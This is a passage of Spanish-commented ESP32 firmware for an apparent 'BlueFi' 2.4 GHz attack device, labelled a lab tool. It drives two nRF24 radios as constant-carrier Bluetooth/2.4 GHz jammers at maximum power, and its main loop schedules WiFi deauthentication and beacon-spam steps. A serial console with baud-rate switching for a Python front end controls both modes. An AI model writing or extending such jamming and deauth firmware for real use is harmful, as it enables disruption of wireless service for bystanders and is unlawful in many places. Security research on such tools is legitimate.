        Serial.println(">>> ACTIVO: Barrido BT/2.4GHz MODO 1 (canales 0-14) <<<");
        break;
      case '2':
        if (btJammingActive) {
          stopAllBt();
        }
        btMode = 2;
        btJammingActive = true;
        if (radiosInitialized) {
          radioHSPI.startConstCarrier(RF24_PA_MAX, btChannel);
          radioVSPI.startConstCarrier(RF24_PA_MAX, btChannel);
        }
        Serial.println(">>> ACTIVO: Barrido BT/2.4GHz MODO 2 (canales 2-79) <<<");
        break;
      case 's':
      case 'S':
        stopAllBt();
        Serial.println(">>> DETENIDO: Barrido BT/2.4GHz APAGADO (OFF) <<<");
        break;
      case 'e':
      case 'E':
        break;
      case 'r':
      case 'R':
        printRadioStatus();
        break;
      case 'm':
      case 'M':
        printBtMenu();
        break;
      default:
        Serial.print("Comando desconocido: ");
        Serial.println(cmd);
        printBtMenu();
        break;
    }
  }

  if (currentMainMode == MAIN_BT) {
    printBtStatus();
  }
}

void enterWifiMode() {
  stopAllBt();
  currentMainMode = MAIN_WIFI;
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true);
  Serial.println("\n>>> MODO WIFI ACTIVADO <<<");
  if (!scriptMode) {
    printWifiMenu();
  }
}

void enterBtMode() {
  stopAllWifi();
  currentMainMode = MAIN_BT;
  Serial.println("\n>>> MODO BT / 2.4GHz ACTIVADO <<<");
  initRadiosOnce();
  if (!scriptMode) {
    printBtMenu();
  }
  printBtStatus();
  printRadioStatus();
}

void printMainMenu() {
  Serial.println("  [w] Modo WIFI");
  Serial.println("  [b] Modo BT / 2.4GHz");
  Serial.println("  [modo] Elegir modo de consola (Script Python / ESP32 nativo)");
  Serial.print("Selecciona opcion (w / b / modo): ");
}

// --- Helper de baud en caliente ---
// Cambia la UART al baud indicado sin tocar pines ni reiniciar el resto
// del firmware. Serial.flush() vacia lo pendiente de TX en el baud viejo
// antes de reconfigurar el divisor. Si tu core ESP32-Arduino es muy
// antiguo y no tiene updateBaudRate(), cambia esa linea por
// Serial.begin(baud); (funciona igual, solo reinicia algo mas de estado).
void setConsoleBaud(uint32_t baud) {
  if (currentBaud == baud) return;
  Serial.flush();
  Serial.updateBaudRate(baud);
  currentBaud = baud;
}

void printConsoleModeOptions(bool isRetry) {
  if (isRetry) {
    Serial.println("\n=== MODO DE CONSOLA (sigue esperando tu respuesta) ===");
  } else {
    Serial.println("\n=== MODO DE CONSOLA ===");
  }
  Serial.printf("(transmitiendo ahora a %lu baud; alterna cada %lus mientras no respondas)\n",
                (unsigned long)currentBaud, (unsigned long)(BAUD_ALT_INTERVAL_MS / 1000));
  Serial.println("  [1] Usar el script Python (Bluefi_console.py) -> fija el baud en 921600");
  if (!isRetry) {
    Serial.println("      -> Menus completos del ESP32 suprimidos (el script");
    Serial.println("         ya los conoce); pedilos a mano con 'menu'/'m' si hace falta.");
  }
  Serial.println("  [2] Usar la consola/menus propios del ESP32 -> fija el baud en 115200");
  if (!isRetry) {
    Serial.println("      -> Para cualquier otro monitor serie (p.ej. la consola");
    Serial.println("         de tu pagina de flasheo). Menus completos automaticos.");
  }
  Serial.print("Selecciona opcion (1/2): ");
}

// Abre el selector de modo de consola. Se llama al primer arranque (NVS
// vacia), o en cualquier momento con el comando 'modo' desde MAIN, WIFI o
// BT -- en esos dos ultimos casos el llamador ya detuvo cualquier ataque
// en curso (stopAllWifi()/stopAllBt()) antes de esto, por seguridad.
//
// Arranca la ventana alternante en 115200 (primera mitad del ciclo, como
// se pidio): quien abra un monitor generico sin configurar nada especial
// tiene una ventana de 5s para verla antes de que salte a 921600.
void promptConsoleMode() {
  currentMainMode = MAIN_MODE_SELECT;
  setConsoleBaud(115200);
  lastBaudSwitchMs = millis();
  printConsoleModeOptions(false);
}

void reprintConsoleModePrompt() {
  lastBaudSwitchMs = millis();
  printConsoleModeOptions(true);
}

// Reintento automatico + alternancia de baud: si nadie respondio en
// BAUD_ALT_INTERVAL_MS, se cambia el baud de la UART al otro valor y se
// reimprime la pregunta de una, sin que el usuario tenga que escribir nada.
void stepModePromptRetry() {
  if (currentMainMode != MAIN_MODE_SELECT) return;
  if (millis() - lastBaudSwitchMs >= BAUD_ALT_INTERVAL_MS) {
    uint32_t nextBaud = (currentBaud == 115200) ? 921600 : 115200;
    setConsoleBaud(nextBaud);
    reprintConsoleModePrompt();
  }
}

void processModeSelectLine(String line) {
  line.trim();
  if (line.length() == 0) return;
  String low = line;
  low.toLowerCase();
  if (low == "m" || low == "menu") {
    reprintConsoleModePrompt();
    return;
  }
  char c = line.charAt(0);
  if (c == '1') {
    scriptMode = true;
    setConsoleBaud(921600);  // fijo para el script Python: ya no alterna
  } else if (c == '2') {
    scriptMode = false;
    setConsoleBaud(115200);  // fijo para consola nativa/CLI/web: ya no alterna
  } else {
    Serial.println("[AVISO] Opcion invalida. Escribe 1 o 2 (o 'm' para ver la pregunta otra vez).");
    reprintConsoleModePrompt();
    return;  // se queda en el selector esperando una respuesta valida
  }
  prefs.putBool("scriptMode", scriptMode);
  modeConfigured = true;
  Serial.printf("[MODO] Guardado en NVS: %s @ %lu baud (persiste tras reinicios; usa 'modo' para cambiarlo sin reflashear)\n",
                scriptMode ? "SCRIPT" : "NATIVO", (unsigned long)currentBaud);
  currentMainMode = MAIN_MENU_SELECT;
  Serial.println();
  Serial.println("==========================================");
  Serial.println("      MENU PRINCIPAL - LAB 2.4 GHz");
  Serial.println("==========================================");
  printMainMenu();
}

void processMainMenuLine(String line) {
  line.trim();
  if (line.length() == 0) return;
  String low = line;
  low.toLowerCase();
  if (low == "modo") {
    promptConsoleMode();
    return;
  }
  char c = low.charAt(0);
  if (c == 'w') {
    enterWifiMode();
  } else if (c == 'b') {
    enterBtMode();
  } else {
    Serial.println("[AVISO] Elige 'w' para WIFI, 'b' para BT, o 'modo' para elegir modo de consola.");
  }
}

void setup() {
  esp_bt_controller_deinit();
  WiFi.mode(WIFI_OFF);

  // Arranca a 921600 (coincide con currentBaud inicial = 921600). Si no
  // hay modo guardado en NVS, promptConsoleMode() lo bajara a 115200 para
  // la primera ventana del selector.
  Serial.begin(currentBaud);
  delay(800);

  prefs.begin("bluefi", false);
  modeConfigured = prefs.isKey("scriptMode");
  if (modeConfigured) {
    scriptMode = prefs.getBool("scriptMode", false);
  }

  Serial.println("\n==========================================");
  Serial.println("      MENU PRINCIPAL - LAB 2.4 GHz");
  Serial.println("==========================================");

  if (!modeConfigured) {
    Serial.println("[PRIMER ARRANQUE] Todavia no hay un modo de consola guardado en NVS.");
    promptConsoleMode();
  } else {
    setConsoleBaud(scriptMode ? 921600 : 115200);  // fija el baud guardado, sin alternar
    Serial.printf("[MODO] Activo: %s @ %lu baud (guardado en NVS; usa 'modo' para cambiarlo sin reflashear)\n",
                  scriptMode ? "SCRIPT" : "NATIVO", (unsigned long)currentBaud);
    printMainMenu();
  }
}

void loop() {
  static String rxBuffer = "";
  while (Serial.available() > 0) {
    char c = Serial.read();
    if (c == '\n' || c == '\r') {
      if (rxBuffer.length() > 0) {
        if (rxBuffer.equalsIgnoreCase("bluefi_id")) {
          Serial.printf("BLUEFI_ID_OK %s\n", scriptMode ? "SCRIPT" : "NATIVO");
        } else if (currentMainMode == MAIN_MENU_SELECT) {
          processMainMenuLine(rxBuffer);
        } else if (currentMainMode == MAIN_MODE_SELECT) {
          processModeSelectLine(rxBuffer);
        } else if (currentMainMode == MAIN_WIFI) {
          handleWifiCommand(rxBuffer);
        } else if (currentMainMode == MAIN_BT) {
          processBtLine(rxBuffer);
        }
        rxBuffer = "";
      }
    } else {
      rxBuffer += c;
    }
  }

  if (currentMainMode == MAIN_MODE_SELECT) {
    stepModePromptRetry();
  }

  if (currentMainMode == MAIN_WIFI) {
    stepAutoScan();
    stepAutoList();
    if (deauthRunning && (millis() - lastDeauthMs >= deauthIntervalMs)) {
      lastDeauthMs = millis();
      sendOneDeauthStep();
    }
    if (beaconSpamRunning && (millis() - lastBeaconMs >= beaconIntervalMs)) {
      lastBeaconMs = millis();
      sendOneBeaconStep();
    }
  } else if (currentMainMode == MAIN_BT && btJammingActive) {
    if (btMode == 1) {
      stepBtModeOne();
    } else {
      stepBtModeTwo();
    }
  }
}